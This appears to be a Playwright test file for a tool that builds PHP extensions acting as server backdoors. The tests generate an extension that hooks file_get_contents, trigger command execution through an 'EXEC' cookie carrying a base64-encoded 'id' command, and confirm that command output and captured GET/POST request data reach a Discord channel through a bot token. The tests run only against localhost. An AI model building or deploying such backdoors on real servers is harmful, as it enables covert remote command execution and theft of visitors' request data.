import { test, expect, request } from '@playwright/test';
import path from 'path';

test("Discord Exfiltration (RCE, Without Debugging)", async({page, request}) =>{

  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
//   await page.getByRole('checkbox', { name: 'Silent Mode (Read GET and' }).check();
  await page.getByRole('radio', { name: 'Call Discord', exact: true }).check();
  await page.getByRole('textbox', { name: 'Discord Channel ID' }).fill(process.env.DISCORD_CHANNEL_ID);
  await page.getByRole('textbox', { name: 'Discord Reset Token' }).fill(process.env.DISCORD_BOT_TOKEN);
  await page.getByRole('button', { name: 'Generate Extension' }).click();
  
  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );
  
  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Choose File' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  // Simple check if Apache server is online
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  // Execute commands
  await request.addCookies([{
    url: "http://localhost",
    name: "EXEC",
    value: "aWQ"
  }])

  apacheResponse = await request.get(
    "http://localhost/test.php"
  );

  await expect(apacheResponse.status()).toBe(200);
  // Check whether Discord received it
    const discordResponse = await request.get(
    `https://discord.com/api/v10/channels/${process.env.DISCORD_CHANNEL_ID}/messages`,
    {
      headers: {
      'Authorization': `Bot ${process.env.DISCORD_BOT_TOKEN}`,
      'User-Agent': 'MyDiscordBot (https://example.com, 1.0.0)', // Important to bypass cloudflare bot firewall
      'Accept': 'application/json',
      'Accept-Language': 'en-US,en;q=0.9',
      'Content-Type': 'application/json',
      }
    }
    );
  if (discordResponse.status() !== 200) {
    console.log(await discordResponse.json()); // This will output Discord's internal error code and message (e.g., "Missing Access" or "Missing Permissions")
  }
  expect(discordResponse.status()).toBe(200);

  const responseJson = await discordResponse.json()
  await expect(responseJson[0].content).toContain("uid=")
})

test("Discord Exfiltration (Silent Mode, Without Debugging)", async({page, request}) =>{

  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
  await page.getByRole('checkbox', { name: 'Silent Mode (Read GET and' }).check();
  await page.getByRole('radio', { name: 'Call Discord', exact: true }).check();
  await page.getByRole('textbox', { name: 'Discord Channel ID' }).fill(process.env.DISCORD_CHANNEL_ID);
  await page.getByRole('textbox', { name: 'Discord Reset Token' }).fill(process.env.DISCORD_BOT_TOKEN);
  await page.getByRole('button', { name: 'Generate Extension' }).click();
  
  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );
  
  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Choose File' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  // Simple check if Apache server is online
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  // Exfiltrate information
  apacheResponse = await request.post(
    "http://localhost/test.php?name=superman",
    {
      data: {
        age: "100"
      }
    }
  );

  await expect(apacheResponse.status()).toBe(200);
  // Check whether Discord received it
    const discordResponse = await request.get(
    `https://discord.com/api/v10/channels/${process.env.DISCORD_CHANNEL_ID}/messages`,
    {
      headers: {
      'Authorization': `Bot ${process.env.DISCORD_BOT_TOKEN}`,
      'User-Agent': 'MyDiscordBot (https://example.com, 1.0.0)', // Important to bypass cloudflare bot firewall
      'Accept': 'application/json',
      'Accept-Language': 'en-US,en;q=0.9',
      'Content-Type': 'application/json',
      }
    }
    );
  if (discordResponse.status() !== 200) {
    console.log(await discordResponse.json()); // This will output Discord's internal error code and message (e.g., "Missing Access" or "Missing Permissions")
  }
  expect(discordResponse.status()).toBe(200);

  const responseJson = await discordResponse.json()
  // await expect(responseJson[0].content).toContain("uid=")
  await expect(responseJson[0].content).toMatch(/GET|POST/)
})